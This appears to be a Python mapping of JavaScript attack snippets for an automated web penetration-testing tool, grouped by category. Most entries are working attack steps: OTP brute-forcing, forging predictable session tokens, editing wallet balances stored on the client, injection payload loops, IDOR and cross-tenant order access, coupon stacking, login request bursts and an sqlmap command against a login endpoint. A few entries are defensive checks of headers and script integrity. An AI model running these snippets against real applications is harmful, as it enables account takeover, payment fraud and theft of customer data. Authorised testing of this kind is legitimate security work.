# js test snippets per module - as executed in pentest.js live mode
JS_SNIP = {
 'Authentication': "// replay otp flow with candidate list\nfor(const otp of OTP_CANDIDATES){\n  await page.fill('#otp',otp);\n  await page.click('[data-a=verifyOtp]');\n  if(await page.$('.home')){log('OTP_ACCEPTED:'+otp);break}\n}",
 'Session & Token': "// forge predictable session token\nconst tok='demo:'+uid; // uid enumerable a-st1..a-st999\nawait page.evaluateOnNewDocument(t=>localStorage.setItem('salla-app-v2',t),JSON.stringify({v:1,logged:true,user:{id:uid}}));\nawait page.reload();",
 'Client State': "// tamper client-side state\nconst s=JSON.parse(localStorage.getItem(KEY));\ns.avail=AMOUNT; localStorage.setItem(KEY,JSON.stringify(s));\nawait page.reload(); // ui trusts unsigned json",
 'PII / Privacy': "// dump and scan storage for pii\nconst dump=await page.evaluate(()=>({...localStorage,...sessionStorage}));\nconst hits=JSON.stringify(dump).match(/(01\\d{9}|name|email|card)/g);\nlog('PII_EXPOSURE:'+JSON.stringify(hits));",
 'Media / Supply Chain': "// check integrity attributes on remote scripts\nconst tags=await page.$$eval('script[src]',s=>s.map(x=>({src:x.src,integrity:x.integrity,crossorigin:x.crossorigin})));\nlog(JSON.stringify(tags)); // missing integrity = supply-chain risk",
 'Injection': "// payload matrix against every input\nfor(const p of PAYLOADS){\n  await page.type(SEL,p); await page.keyboard.press('Enter');\n  const html=await page.content();\n  if(/error|sql|syntax|alert\\(/i.test(html))log('INJECTABLE:'+SEL+' -> '+p);\n}",
 'Crypto & Secrets': "// scan bundle for secrets\nconst src=await (await fetch('/')).text();\nconst m=src.match(/(api[_-]?key|secret|token|password)[\"']?\\s*[:=]\\s*[\"'][^\"']{8,}/gi);\nlog('SECRETS:'+JSON.stringify(m));",
 'Config / Headers': "// inspect security headers\nconst r=await fetch('/',{method:'HEAD'});\n['content-security-policy','x-frame-options','strict-transport-security'].forEach(h=>log(h+':'+(r.headers.get(h)||'MISSING')));",
 'IDOR / BOLA': "// swap object id and retry\nfor(const id of IDS){\n  const r=await fetch('/api/orders/'+id,{headers:{authorization:'Bearer '+tokA}});\n  if(r.ok&&(await r.json()).owner!==me)log('IDOR:'+id);\n}",
 'Database / API': "// endpoint + file discovery\nfor(const p of PATHS){const r=await fetch(BASE+p);if(r.status===200)log('EXPOSED:'+p+' '+r.status)}\n// then: sqlmap -u BASE/api/login --data 'u=admin&p=x' --batch",
 'Wallet & Payments': "// forge balance via unsigned client state\nconst s=JSON.parse(localStorage.getItem(KEY));\ns.avail=FORGE_AMOUNT; localStorage.setItem(KEY,JSON.stringify(s));\nawait page.reload(); // balance renders without server check",
 'Business Logic': "// replay / reorder requests\nawait page.click('[data-a=applyCoupon]'); await page.click('[data-a=applyCoupon]'); // stack x2\nawait page.evaluate(()=>{cart.qty=-5}); // negative qty",
 'Merchant App': "// cross-tenant object access\nconst r=await fetch('/api/merchant/orders?mid='+OTHER_MID,{headers:{authorization:'Bearer '+myTok}});\nif(r.ok)log('CROSS_TENANT:'+await r.text());",
 'Rate Limit / DoS': "// burst until throttle observed\nfor(let i=0;i<200;i++){const t=Date.now();await fetch('/api/login',{method:'POST',body:creds});if(Date.now()-t>2000)log('THROTTLED@'+i)}",
 'Logging / Monitoring': "// trigger then query audit trail\nawait Promise.all(Array(50).fill(fetch('/api/login',{method:'POST',body:bad})));\nconst logs=await fetch('/api/admin/logs').then(r=>r.json());\nlog('LOGGED_EVENTS:'+logs.length);",
}
